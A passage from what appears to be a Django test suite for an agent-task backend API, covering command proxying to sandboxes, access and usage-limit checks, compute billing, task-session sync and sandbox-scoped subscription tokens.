        self, _mock_warm_enabled: MagicMock, _mock_authorship: MagicMock, mock_warm: MagicMock
    ) -> None:
        task = self.create_task()
        run = TaskRun.objects.create(
            task=task, team=self.team, environment=TaskRun.Environment.CLOUD, status=TaskRun.Status.COMPLETED
        )

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/warm/", {"resume_from_run_id": str(run.id)}, format="json"
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.content, b"")
        mock_warm.assert_called_once()

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_pi_rpc_control_command_skips_code_access(self, mock_post):
        reset_sandbox_jwt_key_cache()
        self._mock_agent_response(mock_post, {"jsonrpc": "2.0", "id": "c1", "result": {}})
        self.set_tasks_feature_flag(False)
        task = self.create_task(runtime=Task.Runtime.PI)
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {
                "jsonrpc": "2.0",
                "method": "pi/rpc",
                "id": "c1",
                "params": {"command": {"id": "c1", "type": "get_state"}},
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        mock_post.assert_called_once()

    @parameterized.expand(
        [
            ("signal_report_with_report", Task.OriginProduct.SIGNAL_REPORT),
            ("signals_chat", Task.OriginProduct.SIGNALS_CHAT),
        ]
    )
    @patch("products.tasks.backend.temporal.client.signal_task_followup_message")
    def test_command_user_message_on_inbox_task_needs_no_code_access(self, _name, origin, mock_signal_followup):
        # The Inbox starts interactive runs and drops the user straight into this composer, so
        # replying on its tasks (report Discuss / scout chat) must not require Desktop access.
        from products.signals.backend.models import SignalReport

        self.set_tasks_feature_flag(False)
        task = self.create_task()
        task.origin_product = origin
        task.github_integration = None
        task.github_user_integration = None
        if origin == Task.OriginProduct.SIGNAL_REPORT:
            task.signal_report = SignalReport.objects.create(team=self.team)
        task.save()
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            self._make_user_message(),
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        mock_signal_followup.assert_called_once()

    @patch("products.tasks.backend.temporal.client.signal_task_followup_message")
    def test_command_signals_user_message_without_active_sandbox(self, mock_signal_followup):
        task = self.create_task()
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.QUEUED,
            state={},
        )

        response = self.client.post(
            self._command_url(task, run),
            self._make_user_message(),
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertTrue(response.json()["result"]["queued"])
        mock_signal_followup.assert_called_once_with(
            run.workflow_id, "Hello agent", [], "req-1", self.user.id, None, steer=False
        )

    @patch("products.tasks.backend.temporal.client.signal_task_followup_message")
    def test_command_signals_user_message_artifact_ids(self, mock_signal_followup):
        task = self.create_task()
        run = self._create_run_with_sandbox(task)
        artifact = {
            "id": "artifact-123",
            "name": "spec.pdf",
            "type": "user_attachment",
            "source": "user_attachment",
            "size": 4096,
            "content_type": "application/pdf",
            "storage_path": f"{run.get_artifact_s3_prefix()}/artifact-123_spec.pdf",
            "uploaded_at": "2026-04-16T12:00:00Z",
        }
        run.artifacts = [artifact]
        run.save(update_fields=["artifacts", "updated_at"])

        response = self.client.post(
            self._command_url(task, run),
            {
                "jsonrpc": "2.0",
                "method": "user_message",
                "params": {"content": "See attached", "artifact_ids": ["artifact-123"]},
                "id": "req-attachments",
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertTrue(response.json()["result"]["queued"])
        mock_signal_followup.assert_called_once_with(
            run.workflow_id,
            "See attached",
            ["artifact-123"],
            "req-attachments",
            self.user.id,
            None,
            steer=False,
        )

    @patch("products.tasks.backend.temporal.client.signal_task_followup_message")
    def test_command_returns_502_when_user_message_signal_fails(self, mock_signal_followup):
        mock_signal_followup.side_effect = RuntimeError("temporal unavailable")
        task = self.create_task()
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            self._make_user_message(),
            format="json",
            HTTP_X_POSTHOG_CLIENT_PLATFORM="mobile",
        )

        self.assertEqual(response.status_code, status.HTTP_502_BAD_GATEWAY)
        self.assertEqual(response.json()["error"], "Failed to queue user message for task run")

        task.refresh_from_db()
        self.assertNotIn("mobile_push_user_ids", task.state or {})

    @parameterized.expand(
        [
            ("workflow_missing", TaskRun.Status.IN_PROGRESS, False, 409),
            ("stopping", TaskRun.Status.IN_PROGRESS, True, 502),
            ("cleanup_pending", TaskRun.Status.CANCELLED, True, 502),
            ("hogland_cleanup_pending", TaskRun.Status.CANCELLED, True, 502),
            ("cancelled", TaskRun.Status.CANCELLED, False, 409),
            ("completed", TaskRun.Status.COMPLETED, False, 409),
            ("failed", TaskRun.Status.FAILED, False, 409),
        ]
    )
    @patch("products.tasks.backend.temporal.client.signal_task_followup_message")
    @patch("products.tasks.backend.facade.api.get_sandbox_class_for_sandbox_id")
    def test_command_rejects_user_message_when_run_cannot_accept_it(
        self, _name, run_status, stopping, expected_status, mock_sandbox_class, mock_signal_followup
    ):
        from temporalio.service import RPCError, RPCStatusCode

        task = self.create_task()
        run = self._create_run_with_sandbox(task)
        mock_sandbox_class.return_value.get_by_id.return_value.is_running.return_value = stopping
        run.status = run_status
        if stopping:
            run.state = {**run.state, "cancel_requested_at": django_timezone.now().isoformat()}
        run.save(update_fields=["status", "state", "updated_at"])
        if stopping:
            self._open_sandbox_session(run)
        if not stopping and not run.is_terminal:
            mock_signal_followup.side_effect = RPCError("workflow missing", RPCStatusCode.NOT_FOUND, b"")

        if _name == "hogland_cleanup_pending":
            SandboxSession.objects.for_team(self.team.pk).filter(task_run=run).update(
                sandbox_backend="hogland", ttl_expires_at=django_timezone.now() - timedelta(minutes=1)
            )

        response = self.client.post(
            self._command_url(task, run),
            self._make_user_message(),
            format="json",
        )

        self.assertEqual(response.status_code, expected_status)
        self.assertEqual(
            response.json()["error"],
            "Task run workflow has ended" if expected_status == 409 else "Failed to queue user message for task run",
        )
        if stopping or run.is_terminal:
            mock_signal_followup.assert_not_called()
        run.refresh_from_db()
        self.assertNotIn("pending_followup_messages", run.state)

    @patch("products.tasks.backend.temporal.client.signal_task_followup_message")
    def test_command_returns_502_while_warm_workflow_is_registering(self, mock_signal_followup):
        from temporalio.service import RPCError, RPCStatusCode

        mock_signal_followup.side_effect = RPCError("workflow missing", RPCStatusCode.NOT_FOUND, b"")
        task = self.create_task()
        run = self._create_run_with_sandbox(task)
        run.state = {**run.state, "await_user_message": True}
        run.save(update_fields=["state", "updated_at"])

        response = self.client.post(
            self._command_url(task, run),
            self._make_user_message(),
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_502_BAD_GATEWAY)
        self.assertEqual(response.json()["error"], "Failed to queue user message for task run")

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_rejects_unknown_artifact_ids(self, mock_post):
        reset_sandbox_jwt_key_cache()
        task = self.create_task()
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {
                "jsonrpc": "2.0",
                "method": "user_message",
                "params": {"artifact_ids": ["missing-artifact"]},
                "id": "req-missing-attachment",
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(response.json()["error"], "Some artifact_ids are invalid for this run")
        self.assertEqual(response.json()["missing_artifact_ids"], ["missing-artifact"])
        mock_post.assert_not_called()

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_proxies_cancel(self, mock_post):
        reset_sandbox_jwt_key_cache()
        self._mock_agent_response(
            mock_post,
            {
                "jsonrpc": "2.0",
                "id": "req-2",
                "result": {"cancelled": True},
            },
        )

        task = self.create_task()
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {"jsonrpc": "2.0", "method": "cancel", "id": "req-2"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertTrue(response.json()["result"]["cancelled"])

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_proxies_side_question(self, mock_post):
        reset_sandbox_jwt_key_cache()
        self._mock_agent_response(
            mock_post,
            {"jsonrpc": "2.0", "id": "req-btw", "result": {"answer": "It parses JSONL."}},
        )

        task = self.create_task()
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {
                "jsonrpc": "2.0",
                "method": "side_question",
                "params": {"question": "  what does it do?  "},
                "id": "req-btw",
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["result"]["answer"], "It parses JSONL.")
        forwarded = mock_post.call_args[1]["json"]
        self.assertEqual(forwarded["method"], "side_question")
        self.assertEqual(forwarded["params"]["question"], "what does it do?")

    @parameterized.expand(
        [
            ("desktop_denied", False, Task.OriginProduct.USER_CREATED, "code_access_required"),
            ("posthog_ai_denied", True, Task.OriginProduct.POSTHOG_AI, "task_unavailable"),
        ]
    )
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_side_question_requires_access(
        self, _name: str, desktop_access: bool, origin_product: str, expected_code: str, mock_post
    ):
        self.set_tasks_feature_flag(desktop_access)
        self._posthog_ai_access = tasks_access.PostHogAIAccessDecision.BETA_OFF
        task = self.create_task()
        Task.objects.filter(id=task.id).update(origin_product=origin_product)
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {"jsonrpc": "2.0", "method": "side_question", "params": {"question": "why?"}, "id": "req-btw"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        self.assertEqual(response.json()["code"], expected_code)
        mock_post.assert_not_called()

    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    @patch("products.tasks.backend.logic.services.code_usage_gate.get_posthog_code_usage")
    def test_command_side_question_respects_usage_limit(self, mock_gate, mock_post):
        mock_gate.return_value = OVER_LIMIT
        task = self.create_task()
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {"jsonrpc": "2.0", "method": "side_question", "params": {"question": "why?"}, "id": "req-btw"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_429_TOO_MANY_REQUESTS)
        self.assertEqual(response.json()["code"], "usage_limit_exceeded")
        mock_post.assert_not_called()

    @override_settings(AI_CREDITS_COMPUTE_BILLED_ORIGINS=["slack"])
    def test_compute_usage_returns_only_the_requested_runs_compute_and_its_meter(self):
        rate_start = datetime(2026, 8, 1, tzinfo=UTC)
        rate_card = ComputeRateCard(
            version="test",
            effective_at=rate_start,
            expires_at=None,
            cpu_core_second_usd=Decimal("0.01"),
            memory_gib_second_usd=Decimal("0.01"),
        )
        task = Task.objects.create(
            team=self.team, created_by=self.user, title="Slack task", origin_product=Task.OriginProduct.SLACK
        )
        runs = [TaskRun.objects.create(task=task, team=self.team) for _ in range(2)]
        for run, seconds in zip(runs, (10, 50)):
            SandboxSession.objects.unscoped().create(
                team=self.team,
                task_run=run,
                sandbox_id=f"sandbox-{seconds}",
                origin_product=Task.OriginProduct.SLACK,
                cpu_cores=1,
                memory_gb=1,
                ttl_seconds=3600,
                created_at=rate_start,
                ttl_expires_at=rate_start + timedelta(hours=1),
                user_attributed_at=rate_start,
                ended_at=rate_start + timedelta(seconds=seconds),
            )

        with (
            patch("products.tasks.backend.logic.services.task_usage.COMPUTE_RATE_CARDS", (rate_card,)),
            time_machine.travel(rate_start + timedelta(minutes=5), tick=False),
        ):
            response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{runs[0].id}/compute_usage/")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json(), {"compute_cost_usd": 0.2, "billing_meter": "ai_credits"})

    def test_empty_task_session_returns_read_only_storage_access(self):
        task = self.create_task(runtime=Task.Runtime.PI)
        run = self._create_run_with_sandbox(task)
        task_session = TaskSession.create_for_task(task)
        run.active_task_session = task_session
        run.save(update_fields=["active_task_session"])

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/task_session/")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(
            response.json(),
            {
                "id": str(task_session.id),
                "download_url": None,
                "content_sha256": None,
            },
        )

    @parameterized.expand(
        [
            ("live_run", TaskRun.Status.IN_PROGRESS, 0),
            ("ended_run", TaskRun.Status.COMPLETED, 1),
        ]
    )
    @patch("products.tasks.backend.models.object_storage.tag")
    @patch("posthog.storage.object_storage.write")
    def test_task_session_sync_atomically_replaces_opaque_content(
        self, _name, run_status, ended_run_credential_uses, mock_write, mock_tag
    ):
        task = self.create_task(runtime=Task.Runtime.PI)
        run = self._create_run_with_sandbox(task)
        task_session = TaskSession.create_for_task(task)
        run.active_task_session = task_session
        run.save(update_fields=["active_task_session"])
        self._open_sandbox_session(run)
        TaskRun.objects.filter(id=run.id).update(status=run_status)
        content = b"opaque native session content"
        metric = "posthog_tasks_ended_run_credential_used_total"
        labels = {"surface": "task_run_sandbox_token"}
        counted_before = REGISTRY.get_sample_value(metric, labels) or 0

        response = self.client.generic(
            "POST",
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/task_session_sync/",
            cast(str, content),
            content_type="application/octet-stream",
            HTTP_IF_MATCH='"none"',
            HTTP_X_SANDBOX_ID="sandbox-1",
            HTTP_X_TASK_RUN_TOKEN=create_sandbox_event_ingest_token(run),
        )

        expected_sha256 = hashlib.sha256(content).hexdigest()
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json(), {"id": str(task_session.id), "content_sha256": expected_sha256})
        task_session.refresh_from_db()
        self.assertEqual(task_session.content_sha256, expected_sha256)
        self.assertEqual(task_session.size, len(content))
        self.assertIsNotNone(task_session.object_storage_key)
        mock_write.assert_called_once_with(task_session.object_storage_key, content)
        mock_tag.assert_called_once()
        self.assertEqual((REGISTRY.get_sample_value(metric, labels) or 0) - counted_before, ended_run_credential_uses)

    @patch("posthog.storage.object_storage.delete")
    @patch("posthog.storage.object_storage.write")
    def test_task_session_sync_rejects_stale_content_hash(self, mock_write, mock_delete):
        task = self.create_task(runtime=Task.Runtime.PI)
        run = self._create_run_with_sandbox(task)
        task_session = TaskSession.create_for_task(task)
        task_session.object_storage_key = "task-sessions/current.jsonl"
        task_session.content_sha256 = "current-hash"
        task_session.size = 32
        task_session.save(update_fields=["object_storage_key", "content_sha256", "size"])
        run.active_task_session = task_session
        run.save(update_fields=["active_task_session"])
        self._open_sandbox_session(run)

        response = self.client.generic(
            "POST",
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/task_session_sync/",
            cast(str, b'{"type":"session","version":3}\n'),
            content_type="application/octet-stream",
            HTTP_IF_MATCH='"stale-hash"',
            HTTP_X_SANDBOX_ID="sandbox-1",
            HTTP_X_TASK_RUN_TOKEN=create_sandbox_event_ingest_token(run),
        )

        self.assertEqual(response.status_code, status.HTTP_409_CONFLICT)
        self.assertEqual(response.json()["error"], "The task session content is stale")
        task_session.refresh_from_db()
        self.assertEqual(task_session.object_storage_key, "task-sessions/current.jsonl")
        self.assertEqual(task_session.content_sha256, "current-hash")
        mock_write.assert_called_once()
        mock_delete.assert_called_once()

    @patch("posthog.storage.object_storage.write")
    def test_task_session_sync_rejects_a_closed_or_different_sandbox(self, mock_write):
        task = self.create_task(runtime=Task.Runtime.PI)
        run = self._create_run_with_sandbox(task)
        task_session = TaskSession.create_for_task(task)
        run.active_task_session = task_session
        run.save(update_fields=["active_task_session"])
        self._open_sandbox_session(run, "active-sandbox")

        response = self.client.generic(
            "POST",
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/task_session_sync/",
            cast(str, b'{"type":"session"}\n'),
            content_type="application/octet-stream",
            HTTP_IF_MATCH='"none"',
            HTTP_X_SANDBOX_ID="stale-sandbox",
            HTTP_X_TASK_RUN_TOKEN=create_sandbox_event_ingest_token(run),
        )

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        self.assertEqual(response.json()["detail"], "The task run token is invalid")
        mock_write.assert_not_called()

    @patch("posthog.storage.object_storage.write")
    def test_task_session_sync_rejects_empty_content_before_upload(self, mock_write):
        task = self.create_task(runtime=Task.Runtime.PI)
        run = self._create_run_with_sandbox(task)
        task_session = TaskSession.create_for_task(task)
        run.active_task_session = task_session
        run.save(update_fields=["active_task_session"])
        self._open_sandbox_session(run)

        response = self.client.generic(
            "POST",
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/task_session_sync/",
            cast(str, b""),
            content_type="application/octet-stream",
            HTTP_IF_MATCH='"none"',
            HTTP_X_SANDBOX_ID="sandbox-1",
            HTTP_X_TASK_RUN_TOKEN=create_sandbox_event_ingest_token(run),
        )

        self.assertEqual(response.status_code, status.HTTP_409_CONFLICT)
        self.assertEqual(response.json()["error"], "The task session content size is invalid")
        mock_write.assert_not_called()

    def test_task_session_sync_rejects_missing_task_run_token(self):
        task = self.create_task(runtime=Task.Runtime.PI)
        run = self._create_run_with_sandbox(task)
        task_session = TaskSession.create_for_task(task)
        run.active_task_session = task_session
        run.save(update_fields=["active_task_session"])
        self._open_sandbox_session(run)

        response = self.client.generic(
            "POST",
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/task_session_sync/",
            cast(str, b'{"type":"session"}\n'),
            content_type="application/octet-stream",
            HTTP_IF_MATCH='"none"',
            HTTP_X_SANDBOX_ID="sandbox-1",
        )

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        self.assertEqual(response.json()["detail"], "The task run token is invalid")

    def test_task_session_sync_rejects_oversized_content_length(self):
        task = self.create_task(runtime=Task.Runtime.PI)
        run = self._create_run_with_sandbox(task)

        response = self.client.generic(
            "POST",
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/task_session_sync/",
            cast(str, b"x"),
            content_type="application/octet-stream",
            CONTENT_LENGTH=str(tasks_facade.TASK_SESSION_MAX_SIZE_BYTES + 1),
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(response.json()["detail"], "The task session content size is invalid")

    def _connect_codex(self, user, *, status_value="connected", expires_in=timedelta(hours=1)):
        expires_at = django_timezone.now() + expires_in
        access_token = jwt.encode(
            {"https://api.openai.com/auth": {"chatgpt_account_id": "acct_1", "chatgpt_plan_type": "plus"}},
            "unused",
            algorithm="HS256",
        )
        return UserIntegration.objects.create(
            user=user,
            kind="codex",
            integration_id="acct_1",
            config={"status": status_value, "plan_type": "plus"},
            sensitive_config={
                "access_token": access_token,
                "refresh_token": "rt_stored",
                "access_token_expires_at": expires_at.isoformat(),
            },
        )

    def _create_codex_subscription_run(self, owner, sandbox_id="sandbox-1"):
        task = self.create_task(created_by=owner)
        run = self._create_run_with_sandbox(task)
        run.state = {
            **run.state,
            "codex_model_access": "own-subscription",
            "codex_subscription_user_id": owner.id,
        }
        run.save(update_fields=["state"])
        self._open_sandbox_session(run, sandbox_id)
        return task, run

    def _subscription_token_url(self, task, run):
        return f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/subscription_token/"

    def test_subscription_token_returns_only_a_short_lived_access_token_to_the_runs_sandbox(self):
        owner = self.create_organization_user("codex-owner")
        self._connect_codex(owner)
        task, run = self._create_codex_subscription_run(owner)
        client = self._sandbox_oauth_client(task.id)

        with patch("requests.request") as openai:
            response = client.post(
                self._subscription_token_url(task, run),
                {},
                format="json",
                HTTP_X_TASK_RUN_TOKEN=create_codex_subscription_run_token(run, sandbox_id="sandbox-1"),
            )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        body = response.json()
        self.assertEqual(set(body), {"access_token", "account_id", "plan_type", "expires_at"})
        self.assertEqual(body["account_id"], "acct_1")
        self.assertEqual(body["plan_type"], "plus")
        self.assertNotIn("rt_stored", json.dumps(body))
        openai.assert_not_called()

    @parameterized.expand(
        [
            ("human_session", "session", "sandbox-1", None, status.HTTP_403_FORBIDDEN),
            ("missing_run_token", "sandbox", "sandbox-1", "", status.HTTP_400_BAD_REQUEST),
            ("wrong_sandbox", "sandbox", "other-sandbox", None, status.HTTP_403_FORBIDDEN),
            ("wrong_audience", "sandbox", "sandbox-1", "ingest", status.HTTP_403_FORBIDDEN),
        ]
    )
    def test_subscription_token_refuses_callers_without_the_run_secret(
        self, _name, caller, token_sandbox_id, token_override, expected_status
    ):
        self._connect_codex(self.user)
        task, run = self._create_codex_subscription_run(self.user)
        client = self._sandbox_oauth_client(task.id) if caller == "sandbox" else self.client
        if token_override == "ingest":
            run_token = create_sandbox_event_ingest_token(run)
        elif token_override == "":
            run_token = None
        else:
            run_token = create_codex_subscription_run_token(run, sandbox_id=token_sandbox_id)
        headers = {"X-Task-Run-Token": run_token} if run_token is not None else {}

        response = client.post(self._subscription_token_url(task, run), {}, format="json", headers=headers)

        self.assertEqual(response.status_code, expected_status)
        self.assertNotIn("access_token", response.json())

    def test_subscription_token_reports_a_dead_chatgpt_chain_as_reauth_required(self):
        owner = self.create_organization_user("codex-owner")
        self._connect_codex(owner, status_value="reauth_required")
        task, run = self._create_codex_subscription_run(owner)
        client = self._sandbox_oauth_client(task.id)

        response = client.post(
            self._subscription_token_url(task, run),
            {"rejected_access_token_sha256": "0" * 64},
            format="json",
            HTTP_X_TASK_RUN_TOKEN=create_codex_subscription_run_token(run, sandbox_id="sandbox-1"),
        )

        self.assertEqual(response.status_code, status.HTTP_409_CONFLICT)
        self.assertEqual(response.json()["code"], "reauth_required")

    @patch("posthog.storage.object_storage.get_presigned_url")
    def test_task_session_is_readable_for_a_public_channel_task(self, mock_download_url):
        other_user = self.create_organization_user("task-owner")
        channel = Channel.objects.unscoped().create(team=self.team, name="shared", created_by=other_user)
        task = self.create_task(created_by=other_user, runtime=Task.Runtime.PI)
        task.channel = channel
        task.save(update_fields=["channel"])
        run = self._create_run_with_sandbox(task)
        task_session = TaskSession.create_for_task(task)
        run.active_task_session = task_session
        run.save(update_fields=["active_task_session"])
        mock_download_url.return_value = "https://storage.example/session.jsonl"

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/task_session/")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["id"], str(task_session.id))

    @patch("products.tasks.backend.temporal.client.signal_task_followup_message")
    def test_command_signals_pi_user_message(self, mock_signal_followup):
        task = self.create_task(runtime=Task.Runtime.PI)
        run = self._create_run_with_sandbox(task)
        mock_signal_followup.return_value = True

        response = self.client.post(
            self._command_url(task, run),
            self._make_user_message(),
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(mock_signal_followup.call_args.args[3], "req-1")

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_proxies_pi_rpc(self, mock_post):
        reset_sandbox_jwt_key_cache()
        rpc_response = {
            "type": "response",
            "command": "future_native_command",
            "success": True,
            "data": {"accepted": True},
        }
        self._mock_agent_response(mock_post, {"jsonrpc": "2.0", "id": "native", "result": rpc_response})
        task = self.create_task(runtime=Task.Runtime.PI)
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {
                "jsonrpc": "2.0",
                "method": "pi/rpc",
                "params": {"command": {"id": "native", "type": "future_native_command"}},
                "id": "native",
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["result"], rpc_response)

    @parameterized.expand([("queue_get",), ("queue_clear",)])
    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_proxies_pi_queue_operations(self, method, mock_post):
        reset_sandbox_jwt_key_cache()
        queue = {"steering": ["fix this"], "followUp": ["then summarize"]}
        self._mock_agent_response(mock_post, {"jsonrpc": "2.0", "id": "queue", "result": queue})
        task = self.create_task(runtime=Task.Runtime.PI)
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {"jsonrpc": "2.0", "method": method, "id": "queue"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["result"], queue)

    @parameterized.expand([("queue_get",), ("queue_clear",)])
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_rejects_pi_queue_operations_for_acp(self, method, mock_post):
        task = self.create_task()
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {"jsonrpc": "2.0", "method": method, "id": "queue"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(response.json()["error"], "Pi commands require a Pi task.")
        mock_post.assert_not_called()

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_proxies_close(self, mock_post):
        reset_sandbox_jwt_key_cache()
        self._mock_agent_response(
            mock_post,
            {
                "jsonrpc": "2.0",
                "id": "req-3",
                "result": {"closed": True},
            },
        )

        task = self.create_task()
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {"jsonrpc": "2.0", "method": "close", "id": "req-3"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertTrue(response.json()["result"]["closed"])

    @parameterized.expand([("accepted", True), ("rejected", False)])
    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_proxies_permission_response(self, _name, acknowledged, mock_post):
        reset_sandbox_jwt_key_cache()
        self._mock_agent_response(
            mock_post,
            {"jsonrpc": "2.0", "id": "req-4", "result": {"resolved": acknowledged}},
        )

        task = self.create_task()
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {
                "jsonrpc": "2.0",
                "method": "permission_response",
                "params": {"requestId": "perm-1", "optionId": "allow"},
                "id": "req-4",
            },
            format="json",
            HTTP_X_POSTHOG_CLIENT_PLATFORM="mobile",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        call_kwargs = mock_post.call_args[1]
        self.assertEqual(call_kwargs["json"]["method"], "permission_response")
        self.assertEqual(call_kwargs["json"]["params"]["requestId"], "perm-1")
        self.assertEqual(call_kwargs["json"]["params"]["optionId"], "allow")

        task.refresh_from_db()
        self.assertEqual((task.state or {}).get("mobile_push_user_ids", []), [self.user.id] if acknowledged else [])

    @parameterized.expand(
        [
            ("task_scope_only", ["task:write"], status.HTTP_403_FORBIDDEN),
            ("with_project_write", ["task:write", "project:write"], status.HTTP_200_OK),
        ]
    )
    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_persistent_approval_requires_project_write(self, _name, scopes, expected_status, mock_post):
        reset_sandbox_jwt_key_cache()
        self._mock_agent_response(mock_post, {"jsonrpc": "2.0", "id": "req-4", "result": {"resolved": True}})
        task = self.create_task()
        run = self._create_run_with_sandbox(task)
        api_key_value = generate_random_token_personal()
        PersonalAPIKey.objects.create(
            user=self.user, label="Approver", secure_value=hash_key_value(api_key_value), scopes=scopes
        )
        client = APIClient()
        client.credentials(HTTP_AUTHORIZATION=f"Bearer {api_key_value}")

        response = client.post(
            self._command_url(task, run),
            {
                "jsonrpc": "2.0",
                "method": "permission_response",
                "params": {"requestId": "perm-1", "optionId": "allow", "confirmPersistentApproval": True},
                "id": "req-4",
            },
            format="json",
        )

        assert (response.status_code, mock_post.called) == (expected_status, expected_status == status.HTTP_200_OK)

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_proxies_set_config_option(self, mock_post):
        reset_sandbox_jwt_key_cache()
        self._mock_agent_response(
            mock_post,
            {"jsonrpc": "2.0", "id": "req-5", "result": {"updated": True}},
        )

        task = self.create_task()
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {
                "jsonrpc": "2.0",
                "method": "set_config_option",
                "params": {"configId": "mode", "value": "plan"},
                "id": "req-5",
            },
            format="json",
            HTTP_X_POSTHOG_CLIENT_PLATFORM="mobile",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        call_kwargs = mock_post.call_args[1]
        self.assertEqual(call_kwargs["json"]["method"], "set_config_option")
        self.assertEqual(call_kwargs["json"]["params"]["configId"], "mode")
        self.assertEqual(call_kwargs["json"]["params"]["value"], "plan")

        task.refresh_from_db()
        self.assertNotIn("mobile_push_user_ids", task.state or {})

    @parameterized.expand(
        [
            ("ai_gateway_product", "slack_app"),
            ("billing_product", "posthog_ai"),
            ("gateway_token_hashes", ["a" * 64]),
            ("gateway_token_revoke_pending", True),
            ("codex_apps_disabled", True),
        ]
    )
    @patch("products.tasks.backend.models.TaskRun.publish_stream_state_event")
    def test_patch_cannot_forge_billing_or_gateway_product(self, key, original, _mock_publish):
        task = self.create_task()
        run = TaskRun.objects.create(
            task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS, state={key: original}
        )
        url = f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/"

        response = self.client.patch(url, {"state": {}, "state_remove_keys": [key]}, format="json")
